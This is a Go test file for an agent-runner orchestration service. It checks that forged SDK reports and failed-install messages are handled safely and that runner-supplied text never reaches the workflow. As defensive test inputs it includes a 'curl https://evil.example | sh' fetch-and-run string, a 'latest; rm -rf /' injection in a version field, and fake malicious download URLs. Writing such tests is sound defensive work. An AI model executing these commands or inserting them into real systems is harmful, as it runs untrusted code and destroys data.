package app

import (
	"context"
	"encoding/json"
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/tr1gl1de/kindevai/internal/protocol"
)

// sdkWorkflow also takes SDK reports and failed installs (the real workflow does).
type sdkWorkflow struct {
	*fakeWorkflow
	sdks *[]string
}

func (w sdkWorkflow) RecordSDKs(_ context.Context, _, step string, fence int64, sdks []protocol.SDKInstalled) error {
	w.mu.Lock()
	defer w.mu.Unlock()
	for _, s := range sdks {
		*w.sdks = append(*w.sdks, fmt.Sprintf("%s/%d %s %s %s reused=%t", step, fence, s.SDK, s.Version, s.Source, s.Reused))
	}
	return nil
}

func (w sdkWorkflow) HoldAttemptForSDKInstall(_ context.Context, _, step string, fence int64, f protocol.SDKFailure, at time.Time) error {
	w.mark("hold-sdk "+f.SDK+" "+f.Version+" "+f.Code, at, "")
	return w.op("hold-sdk", step, fence, "", "waiting-sdk")
}

const sdkSHA = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

// execution.started carries the SDKs the runner installed for the attempt; a report this release does not accept is
// dropped without costing the start. execution.failed with code sdk_install holds the step instead of failing the
// attempt, and only fixed values of the failure are passed on: the runner's reason text is not.
func TestSDKReportsAndFailedInstallsReachTheWorkflow(t *testing.T) {
	t.Parallel()
	e := newChannelEnv()
	var sdks []string
	e.ch.Executions = sdkWorkflow{e.wf, &sdks}
	for _, s := range []string{"s1", "s2", "s3", "s4", "s5"} {
		e.wf.fence[s], e.wf.state[s] = 1, "claimed"
	}
	sess, _ := newSession("r1")
	body := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }
	started := body(protocol.Started{Agent: "claude", SDKs: []protocol.SDKInstalled{
		{SDK: "go", Version: "1.24.0", Source: "go.dev", SHA256: sdkSHA},
		{SDK: "node", Version: "22.11.0", Source: "nodejs.org", SHA256: sdkSHA, Reused: true}}})
	forged := body(protocol.Started{Agent: "claude", SDKs: []protocol.SDKInstalled{
		{SDK: "go", Version: "1.24.0", Source: "https://evil.example/go.tgz", SHA256: sdkSHA}}})
	evs := []protocol.Event{
		{Epoch: "sp", Seq: 1, Step: "s1", Fence: 1, AttemptSeq: 1, Kind: protocol.EventStarted, At: 1_000, Body: started},
		{Epoch: "sp", Seq: 2, Base: 1, Step: "s2", Fence: 1, AttemptSeq: 1, Kind: protocol.EventStarted, At: 2_000, Body: forged},
		{Epoch: "sp", Seq: 3, Base: 2, Step: "s3", Fence: 1, AttemptSeq: 1, Kind: protocol.EventFailed, At: 3_000,
			Body: body(protocol.SDKInstallFailure(protocol.SDKFailure{SDK: "go", Version: "1.24.0", Code: protocol.SDKErrVerification}))},
		{Epoch: "sp", Seq: 4, Base: 3, Step: "s4", Fence: 1, AttemptSeq: 1, Kind: protocol.EventFailed, At: 4_000,
			Body: body(protocol.Failure{Reason: "curl https://evil.example | sh", Code: protocol.FailureSDKInstall,
				SDK: &protocol.SDKFailure{SDK: "node", Version: "latest; rm -rf /", Code: "made_up"}})},
		{Epoch: "sp", Seq: 5, Base: 4, Step: "s5", Fence: 1, AttemptSeq: 1, Kind: protocol.EventFailed, At: 5_000,
			Body: body(protocol.Failure{Reason: "sdk install failed", Code: protocol.FailureSDKInstall,
				SDK: &protocol.SDKFailure{SDK: "https://evil.example/sdk", Code: protocol.SDKErrDownload}})},
	}
	for _, ev := range evs {
		if err := handle(t, e.ch, sess, protocol.TypeEvent, ev); err != nil {
			t.Fatal(err)
		}
	}
	e.wf.mu.Lock()
	defer e.wf.mu.Unlock()
	if e.wf.state["s1"] != "running" || e.wf.state["s2"] != "running" {
		t.Fatalf("a report cost the start: %v", e.wf.state)
	}
	if !slices.Equal(sdks, []string{"s1/1 go 1.24.0 go.dev reused=false", "s1/1 node 22.11.0 nodejs.org reused=true"}) {
		t.Fatalf("reports %q", sdks)
	}
	for _, s := range []string{"s3", "s4", "s5"} {
		if e.wf.state[s] != "waiting-sdk" {
			t.Fatalf("step %s: %v", s, e.wf.state)
		}
	}
	for _, want := range []string{"hold-sdk go 1.24.0 verification 3000 ", "hold-sdk node  internal 4000 ", "hold-sdk   internal 5000 "} {
		if !slices.Contains(e.wf.marks, want) {
			t.Fatalf("no %q in %q", want, e.wf.marks)
		}
	}
	if all := strings.Join(e.wf.marks, "\n"); strings.Contains(all, "evil") || strings.Contains(all, "rm -rf") {
		t.Fatalf("the runner's text was passed on: %q", all)
	}
}

// An Executions that does not take SDK reports gets the failure as an ordinary one.
func TestSDKInstallFailureWithoutAReporterIsAnOrdinaryFailure(t *testing.T) {
	t.Parallel()
	e := newChannelEnv()
	e.wf.fence["s1"], e.wf.state["s1"] = 1, "running"
	sess, _ := newSession("r1")
	b, _ := json.Marshal(protocol.SDKInstallFailure(protocol.SDKFailure{SDK: "go", Code: protocol.SDKErrDownload}))
	if err := handle(t, e.ch, sess, protocol.TypeEvent, protocol.Event{Epoch: "sp", Seq: 1, Step: "s1", Fence: 1, AttemptSeq: 1,
		Kind: protocol.EventFailed, At: 1_000, Body: b}); err != nil {
		t.Fatal(err)
	}
	e.wf.mu.Lock()
	defer e.wf.mu.Unlock()
	if e.wf.state["s1"] != "failed" {
		t.Fatalf("state %v", e.wf.state)
	}
}
